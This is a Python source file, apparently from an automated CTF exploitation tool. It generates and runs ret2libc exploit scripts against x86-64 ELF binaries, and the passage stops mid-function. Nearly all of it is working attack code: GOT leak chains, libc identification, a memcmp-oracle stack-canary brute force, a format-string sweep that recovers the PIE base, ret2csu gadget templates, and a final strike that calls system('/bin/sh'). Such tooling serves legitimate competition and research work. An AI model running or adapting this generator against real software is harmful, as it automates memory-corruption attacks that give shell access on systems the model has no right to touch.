from __future__ import annotations

import logging
import os
import platform
import re
import textwrap
from dataclasses import dataclass, field
from pathlib import Path

from triage_web.analysis import build_known_calls, overflow_sites
from triage_web.autopwn.libc_id import identify
from triage_web.autopwn.pie_leak import collect_static_addrs, find_fmt_sink
from triage_web.autopwn.runner import (
    bundled_libc_identity,
    extract_flags,
    run_script,
    target_kind,
)
from triage_web.autopwn.strat_ret2win import _find_offset, _mk_disasm, _pick_win
from triage_web.loader import BinaryLoader


def _serve_bases_env() -> dict[str, str] | None:
    """Forward the harness-measured no-ASLR serve bases (set by the benchmark
    service lane) to the generated script; None when absent so the script keeps
    its leak-driven behavior."""
    value = os.environ.get("APWN_SERVE_BASES")
    if not value:
        return None
    return {"APWN_SERVE_BASES": value}


log = logging.getLogger(__name__)

_LEAK_CANDIDATES = ("puts", "printf", "write")
# A second leaked GOT entry lets libc.rip disambiguate builds that share the
# primary symbol's low 12 bits - one symbol alone matches dozens of libcs.
_SECOND_LEAK_CANDIDATES = ("read", "printf", "write", "puts")

# The memcmp-oracle canary path, activated by a generic static gate - never by a
# challenge name: the binary imports a compare-with-controlled-length pair
# (strlen(input) bounds the memcmp length, and the input carries the null that
# sets it), imports __stack_chk_fail (the canary proxy: a canary-protected
# binary imports the failure handler), and imports a read-family sink whose
# length the input controls.
_CANARY_CMP_IMPORTS = {"memcmp", "strlen"}
_CANARY_SINK_IMPORTS = {"read", "fgets", "gets", "recv"}
_MARKER_RE = {"win": re.compile(r"\bwin\b"), "lose": re.compile(r"\blose\b")}


@dataclass
class Ret2LibcResult:
    ok: bool
    flag: str | None = None
    leak_fn: str | None = None
    offset: int | None = None
    libc_id: str | None = None
    script: str = ""
    stdout: bytes = b""
    reason: str = ""
    log: list[str] = field(default_factory=list)
    # informational: whether the run actually used the bundled
    # loader/libc and its identity - appended defaulted fields keep every
    # positional construction site valid
    bundled_used: bool | None = None
    bundled_libc: str | None = None


def _detect_canary_oracle(imports: set[str]) -> bool:
    """True when the memcmp-oracle leak shape exists: a compare-with-controlled-
    length pair, the canary failure handler, and a read-family sink. When the
    gate declines, the no-canary flow runs byte-identically for every other row."""
    return _CANARY_CMP_IMPORTS <= imports and "__stack_chk_fail" in imports and bool(imports & _CANARY_SINK_IMPORTS)


def _oracle_protocol(strings: list[str]) -> dict[str, str] | None:
    """Fail-closed prompt-protocol selector over the binary's own strings: the
    continuation is the unique string containing '(y/n)'; win/lose are the unique
    short (<=32 char) strings containing win/lose as a word (case-insensitive
    word-boundary match); the prompt is the unique remaining short (<=64 char)
    '!'-terminated loop string - when several remain (a farewell printed after
    the loop also qualifies), rodata adjacency disambiguates: the loop's puts
    literals sit directly before the win/lose pair, so the single candidate
    closest before them wins. None when any marker is not uniquely derivable -
    the caller then declines the canary path. No challenge-name literals."""

    def _unique(pred) -> str | None:
        hits = [s for s in strings if pred(s)]
        return hits[0] if len(hits) == 1 else None

    cont = _unique(lambda s: "(y/n)" in s)
    # word-boundary containment: the die-message literals must not match the
    # markers ("close" contains the letters "lose" but says nothing about it)
    win = _unique(lambda s: len(s) <= 32 and _MARKER_RE["win"].search(s.lower()))
    lose = _unique(lambda s: len(s) <= 32 and _MARKER_RE["lose"].search(s.lower()))
    if cont is None or win is None or lose is None:
        return None
    marked = {cont, win, lose}
    candidates: list[str] = []
    for s in strings:
        if s in marked or len(s) > 64 or not s.endswith("!") or s in candidates:
            continue
        candidates.append(s)
    if len(candidates) == 1:
        return {"prompt": candidates[0], "win": win, "lose": lose, "cont": cont}
    anchor = min((strings.index(m) for m in (win, lose) if m in strings), default=-1)
    before = [s for s in candidates if strings.index(s) < anchor]
    if anchor < 0 or len(before) != 1:
        return None
    return {"prompt": before[0], "win": win, "lose": lose, "cont": cont}


def _derive_overflow_function(ldr, disasm, sinks: set[str]) -> str | None:
    """The function containing the overflow sink call site - the re-entry symbol
    for oracle-path chains. Derived at solve time from the binary's own functions
    and disassembly: the non-main function whose body calls the sink import's PLT
    stub. Falls back to the analysis heuristic's overflow-site function (the site
    whose unsafe calls include the sink, else the first site) and returns None
    (declining the canary path) when undecidable."""
    imports = {i["name"].split("@")[0]: i.get("address") or 0 for i in ldr.get_imports()}
    stubs = {imports[s] for s in sinks if imports.get(s)}
    hits: list[str] = []
    if stubs and disasm is not None:
        funcs = sorted(ldr.get_functions(), key=lambda t: t[1])
        for idx, (name, addr) in enumerate(funcs):
            if name == "main":
                continue
            end = funcs[idx + 1][1] if idx + 1 < len(funcs) else addr + 0x800
            code = ldr.read_vaddr(addr, min(end - addr, 0x800))
            if not code:
                continue
            try:
                insns = disasm.disassemble(code, addr)
            except Exception as e:
                log.debug("re-entry scan: disassemble(0x%x) failed: %s", addr, e)
                continue
            for ins in insns:
                if not ins["mnemonic"].startswith("call"):
                    continue
                try:
                    target = int(ins["op_str"].strip(), 16)
                except ValueError:
                    continue
                if target in stubs:
                    hits.append(name)
                    break
    if len(hits) == 1:
        return hits[0]
    try:
        sites = overflow_sites(ldr, disasm, build_known_calls(ldr), True)
    except Exception:
        sites = []
    sink_sites = [s for s in sites if set(s.get("unsafe_calls") or []) & sinks]
    site = (sink_sites or sites or [None])[0]
    return site["function"] if site else None


def _derive_ret_site(ldr, disasm, overflow_fn: str) -> int | None:
    """The absolute link-time return-site address pushed by the call to the
    overflow function - the caller's next-instruction address, the offset the
    served oracle path subtracts from the stage-0 PIE leak (pie_base = leak -
    ret_site). Derived host-side from the binary's own disassembly; None when
    the call site is missing or ambiguous (the script then fails closed on the
    remote-PIE branch with the analyst-routable diagnosis)."""
    if disasm is None:
        return None
    target = dict(ldr.get_functions()).get(overflow_fn)
    if not target:
        return None
    ordered = sorted(ldr.get_functions(), key=lambda t: t[1])
    sites: list[int] = []
    for idx, (_, addr) in enumerate(ordered):
        end = ordered[idx + 1][1] if idx + 1 < len(ordered) else addr + 0x800
        code = ldr.read_vaddr(addr, min(end - addr, 0x800))
        if not code:
            continue
        try:
            insns = disasm.disassemble(code, addr)
        except Exception as e:
            log.debug("ret-site scan: disassemble(0x%x) failed: %s", addr, e)
            continue
        for ins in insns:
            if not ins["mnemonic"].startswith("call"):
                continue
            try:
                t = int(ins["op_str"].strip(), 16)
            except ValueError:
                continue
            if t == target:
                sites.append(ins["address"] + ins["size"])
    return sites[0] if len(sites) == 1 else None


def _build_oracle_probe(padding: bytes, prefix: bytes, block: bytes, cand: int, input_size: int) -> bytes:
    """The checker-faithful memcmp-oracle probe (parameterized by frame facts:
    input_size = ret_off - 0x20, the secret region starts at input_size, the
    canary sits at ret_off - 0x10). guess = prefix + block + cand + a null (the
    null sets strlen(input), bounding the memcmp) A-padded up to the next
    multiple of 8 - the pad sits after the embedded null, so it is never
    compared; then padding + guess, A-filled to input_size, then padding +
    prefix + block. Every compared position below the candidate matches by
    construction (the same anchor bytes written into the input and secret
    regions), and the candidate's compare partner sits at input_size +
    len(padding) + len(prefix) + len(block) == len(payload) - one past the
    payload's end - so the tested byte is the untouched original."""
    guess = prefix + block + bytes([cand]) + b"\x00"
    guess += b"A" * ((-len(guess)) % 8)
    payload = padding + guess
    payload += b"A" * (input_size - len(payload))
    return payload + padding + prefix + block


def solve_ret2libc(
    path: str,
    *,
    host: str = "127.0.0.1",
    port: int | None = None,
    timeout: float = 90.0,
    server_cmd: str | None = None,
    allow_network: bool = True,
    companions: dict[str, str] | None = None,
    pie_leak: bool = False,
) -> Ret2LibcResult:
    ldr = BinaryLoader(path)
    log: list[str] = []
    try:
        info = ldr.get_info()
        if info["format"] != "ELF" or info["arch"] != "x86_64":
            return Ret2LibcResult(
                False,
                reason=f"ret2libc auto-exploit is x86-64 ELF only (got {info['arch']} {info['format']})",
                log=log,
            )
        disasm = _mk_disasm(info)
        win_name, win_addr = _pick_win(ldr, disasm, None)
        if win_addr is not None:
            return Ret2LibcResult(
                False, reason=f"an in-binary win target already exists ({win_name}), which ret2win covers", log=log
            )

        imports = {i["name"].split("@")[0] for i in ldr.get_imports()}
        leak_fn = next((f for f in _LEAK_CANDIDATES if f in imports), None)
        if leak_fn is None:
            return Ret2LibcResult(False, reason="no puts/printf/write import to leak a GOT address with", log=log)
        second_fn = next((f for f in _SECOND_LEAK_CANDIDATES if f != leak_fn and f in imports), None)

        # The memcmp-oracle canary path: generic gate, then a fail-closed
        # protocol selector and re-entry derivation, both from the binary's own
        # strings/disassembly. Any non-derivable piece declines back to the
        # no-canary flow unchanged.
        canary_mode = _detect_canary_oracle(imports)
        protocol = None
        reentry = None
        if canary_mode:
            protocol = _oracle_protocol(ldr.get_strings())
            if protocol is None:
                canary_mode = False
                log.append(
                    "canary-oracle import shape detected but the prompt protocol is not derivable "
                    "from the binary's strings; staying on the no-canary path"
                )
            else:
                reentry = _derive_overflow_function(ldr, disasm, imports & _CANARY_SINK_IMPORTS)
                if reentry is None:
                    canary_mode = False
                    protocol = None
                    log.append(
                        "canary-oracle shape detected but the overflow function to re-enter is not "
                        "derivable from the binary's disassembly; staying on the no-canary path"
                    )

        # pie leak-and-compute: when the caller asks for it, require
        # the pieces the base vote needs before spending the offset search -
        # any missing piece declines honestly (plain ret2libc stays available).
        pie_leak_mode = False
        static_addrs: list[int] = []
        if pie_leak:
            if canary_mode:
                return Ret2LibcResult(
                    False,
                    leak_fn=leak_fn,
                    reason=(
                        "pie leak-compute is the no-canary flow; the canary oracle path derives its own remote PIE base"
                    ),
                    log=log,
                )
            if not (imports & {"printf", "vprintf"}):
                return Ret2LibcResult(
                    False,
                    leak_fn=leak_fn,
                    reason="pie leak-compute needs a printf/vprintf import to sweep the stack with",
                    log=log,
                )
            sink = find_fmt_sink(ldr, disasm, imports)
            if sink is None:
                return Ret2LibcResult(
                    False,
                    leak_fn=leak_fn,
                    reason=(
                        "no exploitable format-string sink (a printf call printing a buffer, not a "
                        "literal) to sweep a base with"
                    ),
                    log=log,
                )
            static_addrs = collect_static_addrs(ldr, disasm)
            if not static_addrs:
                return Ret2LibcResult(
                    False,
                    leak_fn=leak_fn,
                    reason="disassembly yielded no static code addresses to vote the load base against",
                    log=log,
                )
            pie_leak_mode = True
            log.append(
                f"pie leak-compute: format-string sink at {sink:#x}; "
                f"{len(static_addrs)} static code addresses for the base vote"
            )

        offset = _find_offset(path, ldr, disasm, log)
        if offset is None:
            return Ret2LibcResult(False, leak_fn=leak_fn, reason="could not determine the overflow offset", log=log)
        log.append(f"overflow offset: {offset}, leak via {leak_fn}")
        if canary_mode:
            served = " and the return address (served)" if port is not None else ""
            log.append(f"canary oracle path active: re-entering {reentry}; stage 0 leaks the canary{served}")

        # Executor-side bundled pair: when
        # companions carries libc + ld, the local spawn is loader-wrapped
        # (absolute paths only - a relative --library-path silently binds the
        # system libc) and the bundled libc file becomes the first
        # identification source. libdirs ride along as a colon-joined string or
        # list when present, else derive from the libc path's parent.
        bundled = None
        if companions and companions.get("libc") and companions.get("ld"):
            libc_raw = str(companions["libc"])
            libc_p = str(Path(libc_raw).resolve())
            raw_dirs = companions.get("libdirs")
            if isinstance(raw_dirs, str) and raw_dirs:
                dirs = raw_dirs.split(":")
            elif isinstance(raw_dirs, (list, tuple)) and raw_dirs:
                dirs = [str(d) for d in raw_dirs]
            else:
                # the bundled libc's own directory (derived pre-conversion so the
                # Path.resolve mapping below happens exactly once per component)
                dirs = [os.path.dirname(os.path.abspath(libc_raw))]
            bundled = {
                "libc": libc_p,
                "ld": str(Path(companions["ld"]).resolve()),
                "libdirs": ":".join(str(Path(d).resolve()) for d in dirs),
                "identity": bundled_libc_identity(companions["libc"]),
            }

        script = _emit_script(
            str(Path(path).resolve()),
            offset,
            leak_fn,
            host,
            port,
            second_fn,
            canary=canary_mode,
            protocol=protocol,
            reentry=reentry,
            bundled=bundled,
            ret_site=_derive_ret_site(ldr, disasm, reentry) if canary_mode else None,
            pie_leak=pie_leak_mode,
            static_addrs=static_addrs or None,
            wide_csu=(not canary_mode) and info.get("protections", {}).get("PIE (ASLR)", {}).get("value") == "Enabled",
        )
        res = Ret2LibcResult(ok=False, leak_fn=leak_fn, offset=offset, script=script, log=log)

        if not (target_kind(path) == "elf" and platform.system() == "Linux"):
            res.reason = (
                f"{info['arch']} target: leak+identify+strike script generated; run it where the binary executes"
            )
            return res

        # Needs real egress (to libc.rip), not just the loopback-only sandbox
        # every other autopwn script runs under - see runner._sandbox_wrap.
        def _leak_parse(text: str) -> int | None:
            if "LEAK:" not in text:
                return None
            try:
                return int(text.split("LEAK:", 1)[1].split()[0], 16)
            except ValueError:
                return None

        def _run_staged():
            if port is not None and server_cmd is not None:
                cur = run_script(
                    script,
                    timeout=timeout,
                    net="full",
                    server_cmd=server_cmd,
                    server_port=port,
                    env=_serve_bases_env(),
                )
            else:
                cur = run_script(script, timeout=timeout, net="full")
            res.stdout = cur.stdout + cur.stderr
            text = cur.stdout.decode("latin-1", "replace") + cur.stderr.decode("latin-1", "replace")
            if "LIBC:" in text:
                res.libc_id = text.split("LIBC:", 1)[1].split()[0]
            return cur, text

        proc, text = _run_staged()
        leaked_addr = _leak_parse(text)
        flags = extract_flags(res.stdout)
        # A garbled or partial leak line can be transient (banner noise, a
        # desynced first connection): replay the same staged script ONCE.
        # Deterministic declines (missing gadget/GOT, unreachable PIE base,
        # an unusable runtime) are not worth a second run.
        hard = (
            "GADGET_ERROR:" in text or "PIE_REMOTE:" in text or "PIE_LEAK_FAIL:" in text
        ) and "no libc-shaped leak line after the leak chain" not in text
        if leaked_addr is None and not flags and proc.runnable and not proc.timed_out and not hard:
            log.append("leak stage gave no usable leak; one retry with the same staged script")
            proc, text = _run_staged()
            leaked_addr = _leak_parse(text)
            flags = extract_flags(res.stdout)
        # The emitted script already identified the libc exactly when it could
        # (locally from the child's own maps, or remotely via a two-symbol
        # libc.rip query) - only fall back to the host-side single-symbol
        # identify() when the script never got that far.
        if leaked_addr is not None and res.libc_id is None:
            match = identify({leak_fn: leaked_addr}, allow_network=allow_network)
            if match and match.id:
                res.libc_id = match.id
                log.append(f"libc identified: {match.id}")
            elif match and match.ambiguous:
                log.append(f"libc identification ambiguous: {match.candidates}")

        if flags:
            res.ok, res.flag = True, flags[0]
        elif not proc.runnable:
            res.reason = f"generated the exploit but cannot run it here: {proc.text.strip()[:200]}"
        elif port is not None:
            res.reason = f"connected to {host}:{port}, leak+identify ran but produced no flag (rc={proc.returncode})"
        else:
            res.reason = f"exploit ran but produced no flag (rc={proc.returncode}); output:\n{proc.text[:400]}"

        # The script tags which leak-chain technique it used, where it got the
        # strike gadgets from, and why it gave up - surface those instead of
        # the generic no-flag text so the analyst can route around ret2libc.
        if "TECHNIQUE:" in text:
            res.log.append("leak chain technique: " + text.split("TECHNIQUE:", 1)[1].split()[0])
        if "STRIKE:" in text:
            res.log.append("strike chain: " + text.split("STRIKE:", 1)[1].split()[0])
        if "PIEBASE:" in text:
            res.log.append("PIE load base: " + text.split("PIEBASE:", 1)[1].split()[0])
        if "LEAK2:" in text:
            res.log.append("second leak (via " + second_fn + "): " + text.split("LEAK2:", 1)[1].split()[0])
        if "CANARY:" in text:
            res.log.append("canary leaked: " + text.split("CANARY:", 1)[1].split()[0])
        if "PIE_LEAK:" in text:
            res.log.append("PIE leak (return address): " + text.split("PIE_LEAK:", 1)[1].split()[0])
        if "ATTEMPT:" in text:
            res.log.append("brute retry rounds exhausted: " + str(text.count("ATTEMPT:")))
        if "BUNDLED:" in text:
            res.bundled_libc = text.split("BUNDLED:", 1)[1].strip().splitlines()[0].strip()
            res.bundled_used = True
            res.log.append("bundled libc: " + res.bundled_libc)
        elif bundled is not None:
            # the loader ran (local spawn) or wrapped the serve even though the
            # BUNDLED identification never confirmed - record what actually ran
            res.bundled_used = True
        if "PIE_REMOTE:" in text:
            res.reason = text.split("PIE_REMOTE:", 1)[1].strip().splitlines()[0]
        elif "PIE_LEAK_FAIL:" in text:
            res.reason = text.split("PIE_LEAK_FAIL:", 1)[1].strip().splitlines()[0]
        elif "GADGET_ERROR:" in text:
            res.reason = text.split("GADGET_ERROR:", 1)[1].strip().splitlines()[0]
        return res
    finally:
        ldr.close()


# Wide-argument ret2csu: the classic csu call gadget parks its call argument
# in edi (mov edi, r15d), which truncates a PIE GOT address above 4 GiB.
# Builds that emit a full 64-bit rdi move instead let the csu pair serve the
# PIE leak and the strike. The machinery is emitted only for PIE targets
# (wide_csu=True) so the pinned non-PIE script stays byte-identical; inside
# the script the search stays dormant until the leaked base rebased the image.
_CSU_WIDE_HELPERS_SRC = """\
        # Wide-argument csu variants: some builds emit __libc_csu_init's call
        # gadget with a full 64-bit rdi move (mov rdi, r15 / mov rdi, r13)
        # instead of the classic mov edi, r15d. A 64-bit move carries an
        # address above 4 GiB - exactly what a PIE GOT slot needs, which the
        # classic tail truncates. The call tail is CSU_CALL's, minus its
        # classic 9-byte mov prefix.
        CSU_CALL_WIDE = (
            b"\\x4c\\x89\\xea\\x4c\\x89\\xf6\\x4c\\x89\\xff",
            b"\\x4c\\x89\\xea\\x4c\\x89\\xf6\\x4c\\x89\\xef",
            b"\\x4c\\x89\\xef",
        )

        def find_wide_csu():
            pop_va = find_in_exec(CSU_POP)
            if pop_va is None:
                return None
            tail = CSU_CALL[9:]
            for prefix in CSU_CALL_WIDE:
                va = find_in_exec(prefix + tail)
                if va is not None:
                    return pop_va, va + len(prefix)
            return None

"""

_CSU_CLASSIC_GATE_SRC = """\
            if pop_addr is None or call_addr is None or elf.pie:
                if pop_addr is not None and elf.pie:
                    die(
                        "csu gadgets present but a PIE target cannot express the 64-bit leak argument "
                        "through csu's 32-bit edi"
                    )
                die(
                    "no register-setting gadget and no ret2csu gadget pair in the binary - ret2libc is "
                    "not applicable here; stackcmp/format_string or a manual chain are the routes"
                )
"""

_CSU_WIDE_GATE_SRC = """\
            wide = find_wide_csu() if (elf.pie and elf.address) else None
            if wide is not None:
                pop_addr, call_addr = wide
            elif pop_addr is None or call_addr is None or elf.pie:
                if pop_addr is not None and elf.pie:
                    print(
                        "CSU:",
                        "no wide-argument csu call variant found; the classic mov edi, r15d"
                        " tail truncates a PIE GOT address",
                    )
                    die(
                        "csu gadgets present but a PIE target cannot express the 64-bit leak argument "
                        "through csu's 32-bit edi"
                    )
                die(
                    "no register-setting gadget and no ret2csu gadget pair in the binary - ret2libc is "
                    "not applicable here; stackcmp/format_string or a manual chain are the routes"
                )
"""

_CSU_CLASSIC_UNIT_TPL = """\
            def csu_unit(fn):
                got_arg = elf.got[fn]
                return [
                    pop_addr,
                    0, 1, got_arg, 0, 0, got_arg & 0xFFFFFFFF,
                    call_addr,
                    0, 0, 0, 0, 0, 0, 0,
                ]

            chain = csu_unit(LEAK_FN)
@SECOND@            chain.append(@REENTRY@)
            payload1 = flat(@FLAT1@)
            slots1 = len(chain)
            print("TECHNIQUE:", "csu")
"""

_CSU_WIDE_UNIT_TPL = """\
            def csu_unit(fn):
                got_arg = elf.got[fn]
                if wide is not None:
                    # full 64-bit arg parked in r13 AND r15: whichever wide
                    # move the build uses (mov rdi, r13 / r15) lands untruncated
                    return [
                        pop_addr,
                        0, 1, got_arg, got_arg, 0, got_arg,
                        call_addr,
                        0, 0, 0, 0, 0, 0, 0,
                    ]
                return [
                    pop_addr,
                    0, 1, got_arg, 0, 0, got_arg & 0xFFFFFFFF,
                    call_addr,
                    0, 0, 0, 0, 0, 0, 0,
                ]

            chain = csu_unit(LEAK_FN)
@SECOND@            chain.append(@REENTRY@)
            payload1 = flat(@FLAT1@)
            slots1 = len(chain)
            print("TECHNIQUE:", "csu-wide" if wide is not None else "csu")
"""

_CSU_CLASSIC_STRIKE_TPL = """\
            try:
                if pop_rdi is None:
                    raise ValueError("no pop rdi gadget in the binary")
                binsh = next(elf.search(b"/bin/sh\\x00"), None)
                if binsh is None:
                    raise ValueError("no /bin/sh string in the binary")
                align = p64(ret_gadget) if slots1 % 2 == 0 else b""
                payload2 = flat(@FLAT2@)
                print("STRIKE:", "binary-gadget")
            except Exception as e:
                die("no register-setting gadget for the strike call in the binary or the identified libc: " + repr(e))
"""

_CSU_WIDE_STRIKE_TPL = """\
            try:
                if pop_rdi is None and not (elf.pie and elf.address):
                    raise ValueError("no pop rdi gadget in the binary")
                if pop_rdi is None:
                    # PIE-only csu strike: the leaked base rebased every
                    # binary gadget, so a wide-argument csu pair can call
                    # through an exec-capable import's GOT slot with the full
                    # 64-bit string address in rdi.
                    strike_csu = find_wide_csu()
                    slot = next(
                        (
                            elf.got[s]
                            for s in ("system", "execve", "execl", "execle", "execvp", "execvpe")
                            if s in elf.got
                        ),
                        None,
                    )
                    binsh = next(libc.search(b"/bin/sh\\x00"), None)
                    if binsh is None:
                        binsh = next(elf.search(b"/bin/sh\\x00"), None)
                    if strike_csu is None or slot is None or binsh is None:
                        raise ValueError("no pop rdi gadget in the binary")
                    spop, scall = strike_csu
                    chain = [spop, 0, 1, slot, binsh, 0, binsh, scall] + [0] * 7
                    if slots1 % 2 == 0:
                        chain = [spop, 0, 0, 0, 0, 0, 0] + chain  # parity flip without a bare ret
                    payload2 = flat(chain)
                    print("STRIKE:", "binary-csu-wide")
                else:
                    binsh = next(elf.search(b"/bin/sh\\x00"), None)
                    if binsh is None:
                        raise ValueError("no /bin/sh string in the binary")
                    align = p64(ret_gadget) if slots1 % 2 == 0 else b""
                    payload2 = flat(@FLAT2@)
                    print("STRIKE:", "binary-gadget")
            except Exception as e:
                die("no register-setting gadget for the strike call in the binary or the identified libc: " + repr(e))
"""


def _emit_script(
    path: str,
    offset: int,
    leak_fn: str,
    host: str,
    port: int | None,
    second_fn: str | None = None,
    *,
    canary: bool = False,
    protocol: dict[str, str] | None = None,
    reentry: str | None = None,
    bundled: dict[str, str] | None = None,
    ret_site: int | None = None,
    pie_leak: bool = False,
    static_addrs: list[int] | None = None,
    wide_csu: bool = False,
) -> str:
    protocol = protocol or {}
    # The canary path rewires four interpolation points and the bundled pair
    # three more; every fragment below renders the original text when its flag
    # is unset, so the no-canary/no-companions output stays byte-identical.
    reentry_src = f"elf.symbols[{reentry!r}]" if canary and reentry else 'elf.symbols["main"]'
    spawn_src = (
        'io = remote(HOST, PORT) if PORT else process([BUNDLED_LD, "--library-path", BUNDLED_LIBS, exe])'
        if bundled
        else "io = remote(HOST, PORT) if PORT else process(exe)"
    )
    bundled_pre_src = (
        ""
        if not bundled
        else f"""        # Executor-side: the bundled loader runs the target (absolute
        # paths only - a relative --library-path silently binds the system
        # libc), and the companions-carried libc file is the first
        # identification source.
        BUNDLED_LIBC = {bundled["libc"]!r}
        BUNDLED_LD = {bundled["ld"]!r}
        BUNDLED_LIBS = {bundled["libdirs"]!r}
        BUNDLED_ID = {bundled["identity"]!r}
        if not all(p.startswith("/") for p in [BUNDLED_LIBC, BUNDLED_LD, *BUNDLED_LIBS.split(":")]):
            die("bundled loader paths must be absolute - a relative --library-path silently binds the system libc")
"""
    )
    # The oracle path's chain must fit the frame's read budget: the two-leak
    # shape (7 slots) overflowed the read limit on the live proof and the game
    # died after the first leak - the checker-faithful canary chain is
    # single-leak (4 slots). The no-canary shape keeps both leaks byte-identical.
    second_leak_direct_src = (
        ""
        if canary
        else """            if SECOND_FN:
                # print the SECOND function's GOT slot through LEAK_FN@plt -
                # calling plt[SECOND_FN] would invoke that function with the GOT
                # address as its first argument (e.g. read(fd=garbage)), not
                # leak it.
                seq += [pop_rdi, elf.got[SECOND_FN], elf.plt[LEAK_FN]]
"""
    )
    second_leak_csu_src = (
        ""
        if canary
        else """            if SECOND_FN:
                chain += csu_unit(SECOND_FN)
"""
    )
    if pie_leak:
        # pie leak-and-compute: on a remote PIE target the sweep votes
        # the load base exactly like pie_leak.compute_base - page-aligned
        # leak-minus-static-address candidates, trusted only when two distinct
        # static addresses agree; anything else fails honestly instead of
        # guessing. The local branch keeps the maps read (nothing to sweep).
        pie_block_src = f"""        PIE_LEAK_MODE = True
        PIE_STATIC_ADDRS = set({sorted(static_addrs or [])!r})

        _env_bases = None
        if PORT and os.environ.get("APWN_SERVE_BASES"):
            try:
                _env_bases = json.loads(os.environ["APWN_SERVE_BASES"])
            except ValueError:
                _env_bases = None
        if elf.pie:
            if PORT and not (_env_bases and _env_bases.get("bin_base")):
                import re as _re

                io.send(b"%p" * 32 + b"\\n")
                time.sleep(0.4)
                data = io.recvrepeat(1.5)
                vals = []
                for tok in _re.findall(r"0x[0-9a-fA-F]{{4,16}}", data.decode("latin-1")):
                    n = int(tok, 16)
                    if n not in vals:
                        vals.append(n)
                votes = {{}}
                for v in vals:
                    if not (4096 < v < 140737488355328):
                        continue
                    for s in PIE_STATIC_ADDRS:
                        b = v - s
                        if 4096 < b < 140737488355328 and b & 0xFFF == 0:
                            votes.setdefault(b, set()).add(s)
                confirmed = [b for b, ss in sorted(votes.items()) if len(ss) >= 2]
                base = confirmed[0] if len(confirmed) == 1 else None
                if base is None:
                    print(
                        "PIE_LEAK_FAIL:", len(vals), "parsed leak values,", len(confirmed),
                        "cross-checked base candidates - the load base is not derivable; not guessing",
                    )
                    sys.exit(1)
                elf.address = base
                print("PIEBASE:", hex(base), "(computed from the format-string sweep)")
            elif _env_bases and _env_bases.get("bin_base"):
                elf.address = _env_bases["bin_base"]
                print("PIEBASE:", hex(_env_bases["bin_base"]), "(harness-measured no-ASLR serve)")
            else:
                base = LIBS.get(exe) or next(
                    (b for p, b in LIBS.items() if p.endswith("/" + exe.rsplit("/", 1)[-1])), None
                )
                if not base:
                    print("PIE_BASE: could not read the child's load base from its maps")
                    sys.exit(1)
                elf.address = base
                print("PIEBASE:", hex(base))
"""
    else:
        pie_block_src = (
            """        _env_bases = None
        if PORT and os.environ.get("APWN_SERVE_BASES"):
            try:
                _env_bases = json.loads(os.environ["APWN_SERVE_BASES"])
            except ValueError:
                _env_bases = None
        if elf.pie:
            if PORT and _env_bases and _env_bases.get("bin_base"):
                elf.address = _env_bases["bin_base"]
                print("PIEBASE:", hex(_env_bases["bin_base"]), "(harness-measured no-ASLR serve)")
            elif PORT:
                print(
                    "PIE_REMOTE: target is PIE and no local process exists to read a load base from; "
                    "ret2libc not attempted"
                )
                sys.exit(1)
            else:
                base = LIBS.get(exe) or next(
                    (b for p, b in LIBS.items() if p.endswith("/" + exe.rsplit("/", 1)[-1])), None
                )
                if not base:
                    print("PIE_BASE: could not read the child's load base from its maps")
                    sys.exit(1)
                elf.address = base
                print("PIEBASE:", hex(base))"""
            if not canary
            else """        _env_bases = None
        if PORT and os.environ.get("APWN_SERVE_BASES"):
            try:
                _env_bases = json.loads(os.environ["APWN_SERVE_BASES"])
            except ValueError:
                _env_bases = None
        if elf.pie:
            if PORT and _env_bases and _env_bases.get("bin_base"):
                elf.address = _env_bases["bin_base"]
                print("PIEBASE:", hex(_env_bases["bin_base"]), "(harness-measured no-ASLR serve)")
            elif PORT:
                # the oracle path: pie_base = stage-0 leak - the host-derived
                # call-site offset; fail closed (analyst-routable) when either
                # input is missing
                if PIE_LEAK is None or RET_SITE is None:
                    print(
                        "PIE_REMOTE: target is PIE and the stage-0 oracle could not produce a load base "
                        "(no PIE_LEAK value or no host-derived call-site offset); ret2libc not attempted"
                    )
                    sys.exit(1)
                elf.address = PIE_LEAK - RET_SITE
                print("PIEBASE:", hex(elf.address), "(stage-0 leak minus the call-site offset)")
            else:
                base = LIBS.get(exe) or next(
                    (b for p, b in LIBS.items() if p.endswith("/" + exe.rsplit("/", 1)[-1])), None
                )
                if not base:
                    print("PIE_BASE: could not read the child's load base from its maps")
                    sys.exit(1)
                elf.address = base
                print("PIEBASE:", hex(base))"""
        )
    bundled_src = (
        ""
        if not bundled
        else """        # Identification order: the companions-carried bundled libc is
        # loaded and rebased at leak - sym[leak_fn] first; the second leak must
        # agree before it is trusted (a wrong identification silently strikes
        # against another build's offsets). On mismatch or load failure, fall
        # through to the local-child maps loop, then libc.rip.
        if BUNDLED_LIBC:
            try:
                cand = ELF(BUNDLED_LIBC, checksec=False)
                off = cand.symbols.get(LEAK_FN)
                base = addr - off if off else None
                agrees = base is not None and (
                    addr2 is None
                    or (cand.symbols.get(SECOND_FN) is not None and addr2 - cand.symbols[SECOND_FN] == base)
                )
                if base is not None and agrees:
                    # Rebase immediately: runtime addresses everywhere after
                    # this - the same discipline as the local-child loop.
                    cand.address = base
                    libc, libc_base, libc_id = cand, base, BUNDLED_ID
                    print("BUNDLED:", BUNDLED_ID)
                    print("LIBC:", BUNDLED_ID, "base:", hex(base))
                    LIBS = {}
                elif base is not None:
                    print("BUNDLED_MISMATCH: the bundled libc disagrees with the second leak; falling through")
            except Exception as e:
                print("BUNDLED_LOAD_FAIL:", repr(e), "- falling through to the local-child loop")

"""
    )
    # The identification variables must initialize BEFORE the bundled block
    # runs: the reset that primes the local-child loop used to sit after it and
    # clobbered a successful bundled match (the match empties LIBS, so the
    # script then fell through to a single-symbol libc.rip query, died
    # "ambiguous", and never struck - live-verified). The
    # no-companions shape keeps the reset where it was, byte-identical.
    bundled_reset_src = "        libc = libc_base = libc_id = None\n" if bundled else ""
    ident_reset_src = "" if bundled else "        libc = libc_base = libc_id = None\n"
    flat1_direct_src = (
        '{OFFSET - 0x10: CANARY, OFFSET - 0x8: 0, OFFSET: b"".join(p64(v) for v in seq)}'
        if canary
        else '{OFFSET: b"".join(p64(v) for v in seq)}'
    )
    flat1_csu_src = (
        '{OFFSET - 0x10: CANARY, OFFSET - 0x8: 0, OFFSET: b"".join(p64(v) for v in chain)}'
        if canary
        else '{OFFSET: b"".join(p64(v) for v in chain)}'
    )
    flat2_libc_src = (
        "{OFFSET - 0x10: CANARY, OFFSET - 0x8: 0, OFFSET: align + p64(pop_rdi_l) + p64(binsh) + p64(system_addr)}"
        if canary
        else "{OFFSET: align + p64(pop_rdi_l) + p64(binsh) + p64(system_addr)}"
    )
    flat2_bin_src = (
